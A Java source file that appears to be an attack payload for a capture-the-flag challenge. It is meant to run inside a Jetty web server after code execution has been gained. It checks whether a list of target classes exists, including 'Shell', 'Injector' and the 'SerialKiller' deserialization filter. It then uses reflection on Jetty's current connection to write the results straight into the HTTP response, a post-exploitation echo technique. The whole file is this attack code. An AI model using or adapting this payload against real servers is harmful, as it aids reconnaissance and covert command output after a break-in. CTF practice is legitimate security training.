import java.nio.charset.StandardCharsets;

public class EnumProbe {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes(StandardCharsets.UTF_8));
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder("ENUM-PROBE-BEGIN\n");
    String[] names = {
      "ctf.blueshark.book.Carrier",
      "ctf.blueshark.book.ShelfNote",
      "ctf.blueshark.book.CcBook$Servlet",
      "ctf.blueshark.book.KleeBook$Servlet",
      "ctf.blueshark.book.ModuleGate",
      "ctf.blueshark.book.Lobby",
      "ctf.blueshark.book.Shell",
      "ctf.blueshark.book.SerialKiller",
      "ctf.blueshark.book.Injector"
    };
    for (String n : names) {
      try { Class.forName(n); sb.append("YES ").append(n).append("\n"); }
      catch (Throwable t) { sb.append("NO  ").append(n).append(" : ").append(t.getClass().getSimpleName()).append("\n"); }
    }
    sb.append("ENUM-PROBE-END\n");
    echo(sb.toString());
  }
}
